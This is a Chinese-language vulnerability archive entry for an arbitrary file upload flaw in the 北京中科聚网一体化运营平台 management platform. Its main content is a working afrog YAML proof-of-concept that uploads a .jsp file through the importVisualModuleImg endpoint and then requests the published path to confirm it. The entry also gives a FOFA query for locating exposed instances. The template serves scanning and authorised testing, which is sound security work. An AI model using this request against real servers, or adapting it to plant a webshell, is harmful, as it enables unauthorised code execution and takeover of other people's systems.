---
title: 'zhongkejuwang-importvisualmoduleimg-fileupload: 北京中科聚网一体化运营平台importVisualModuleImg接口存在文件上传漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 北京中科聚网一体化运营平台
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/zhongkejuwang-importvisualmoduleimg-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/aweP4gYhT2njDjVCuvnQiM3wgw1WU04X1uRKR0X8hIw446YxPa5PxwzEcbdEqRZKhKTK5vIgskWRWxOfpAY9TbXF2TsERFxtRUBjvr1UsBsqJyhkLmBrCJhyq3S8YTepLLGkEWKCDhUmIg1e91qKyNJgfD3FkRO83jhfK6ZOurwuiACrWGHqw0dF-hZrGLOg3NahKi5g3DlIcucyH1iU
references:
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E5%8C%97%E4%BA%AC%E4%B8%AD%E7%A7%91%E8%81%9A%E7%BD%91/%E5%8C%97%E4%BA%AC%E4%B8%AD%E7%A7%91%E8%81%9A%E7%BD%91%E4%B8%80%E4%BD%93%E5%8C%96%E8%BF%90%E8%90%A5%E5%B9%B3%E5%8F%B0importVisualModuleImg%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.secevery.com/toBugInfo?id=1814248277961515009
- https://cn-sec.com/archives/2925137.html
- https://cn-sec.com/archives/2988526.html
- https://github.com/admin772/POC/blob/main/%E5%8C%97%E4%BA%AC%E4%B8%AD%E7%A7%91%E8%81%9A%E7%BD%91/%E5%8C%97%E4%BA%AC%E4%B8%AD%E7%A7%91%E8%81%9A%E7%BD%91%E4%B8%80%E4%BD%93%E5%8C%96%E8%BF%90%E8%90%A5%E5%B9%B3%E5%8F%B0importVisualModuleImg%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
---

# zhongkejuwang-importvisualmoduleimg-fileupload: 北京中科聚网一体化运营平台importVisualModuleImg接口存在文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/aweP4gYhT2njDjVCuvnQiM3wgw1WU04X1uRKR0X8hIw446YxPa5PxwzEcbdEqRZKhKTK5vIgskWRWxOfpAY9TbXF2TsERFxtRUBjvr1UsBsqJyhkLmBrCJhyq3S8YTepLLGkEWKCDhUmIg1e91qKyNJgfD3FkRO83jhfK6ZOurwuiACrWGHqw0dF-hZrGLOg3NahKi5g3DlIcucyH1iU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：北京中科聚网一体化运营平台
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

北京中科聚网信息技术有限公司的一体化运营平台是一个综合性的信息系统，旨在为企业或机构提供全方位的运营支持和管理服务。北京中科聚网信息技术有限公司一体化运营平台importVisualModuleImg接口存在文件上传漏洞，攻击者可利用此漏洞上传任意文件获取服务器权限。fofa：title="一体化运营平台" || body="thirdparty/ueditor/WordPaster"

## PoC

```yaml
id: zhongkejuwang-importvisualmoduleimg-fileupload
info:
  name: 北京中科聚网一体化运营平台importVisualModuleImg接口存在文件上传漏洞
  author: avic123
  severity: critical
  verified: true
  description: |
    北京中科聚网信息技术有限公司的一体化运营平台是一个综合性的信息系统，旨在为企业或机构提供全方位的运营支持和管理服务。北京中科聚网信息技术有限公司一体化运营平台importVisualModuleImg接口存在文件上传漏洞，攻击者可利用此漏洞上传任意文件获取服务器权限。
    fofa：title="一体化运营平台" || body="thirdparty/ueditor/WordPaster"
  reference:
    - https://cn-sec.com/archives/2994211.html
  tags: zhongkejuwang,fileupload
  created: 2025/03/13

set:
  hostname: request.url.host
  randstr: randomLowercase(8)
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /manage/tplresource/importVisualModuleImg?moduleId=2
      headers:
        Content-Type: multipart/form-data; boundary=--------{{rboundary}}
      body: |
        ----------{{rboundary}}
        Content-Disposition: form-data; name="file";filename="{{randstr}}.jsp"

        {{randstr}}
        ----------{{rboundary}}--
    expression: response.status == 200 &&  response.body.bcontains(b'"pubUrl":')
    output:
      search: '"\"pubUrl\":\"(?P<pubUrl>.*?)\"".bsubmatch(response.body)'
      pubUrl: search["pubUrl"]
  r1:
    request:
      method: GET
      path: /{{pubUrl}}
    expression: response.status == 200 && response.body.bcontains(bytes(randstr))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_zhongkejuwang-importvisualmoduleimg-fileupload-北京中科聚网一体化运营平台importvisualmoduleimg接口存在文件上传漏.yaml`](../../pocs/2025/2025_zhongkejuwang-importvisualmoduleimg-fileupload-北京中科聚网一体化运营平台importvisualmoduleimg接口存在文件上传漏.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/zhongkejuwang-importvisualmoduleimg-fileupload.yaml
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E5%8C%97%E4%BA%AC%E4%B8%AD%E7%A7%91%E8%81%9A%E7%BD%91/%E5%8C%97%E4%BA%AC%E4%B8%AD%E7%A7%91%E8%81%9A%E7%BD%91%E4%B8%80%E4%BD%93%E5%8C%96%E8%BF%90%E8%90%A5%E5%B9%B3%E5%8F%B0importVisualModuleImg%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.secevery.com/toBugInfo?id=1814248277961515009
- https://cn-sec.com/archives/2925137.html
- https://cn-sec.com/archives/2988526.html
- https://github.com/admin772/POC/blob/main/%E5%8C%97%E4%BA%AC%E4%B8%AD%E7%A7%91%E8%81%9A%E7%BD%91/%E5%8C%97%E4%BA%AC%E4%B8%AD%E7%A7%91%E8%81%9A%E7%BD%91%E4%B8%80%E4%BD%93%E5%8C%96%E8%BF%90%E8%90%A5%E5%B9%B3%E5%8F%B0importVisualModuleImg%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
